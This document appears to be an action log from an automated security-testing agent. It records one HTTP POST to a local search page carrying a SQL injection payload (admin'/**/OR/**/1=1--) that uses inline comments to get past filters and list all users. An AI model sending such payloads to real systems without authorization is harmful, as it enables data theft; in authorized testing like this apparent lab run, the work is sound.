# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送内联注释绕过payload列出所有用户

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if response shows user list","directly_call_identifier":"sqli_list_users_inline_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin'/**/OR/**/1=1--/**/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"发送内联注释绕过payload列出所有用户","identifier":"sqli_list_users_inline_comment","next_movements":[{"id":"sqli_list_all_users","op":"doing"}]}
```

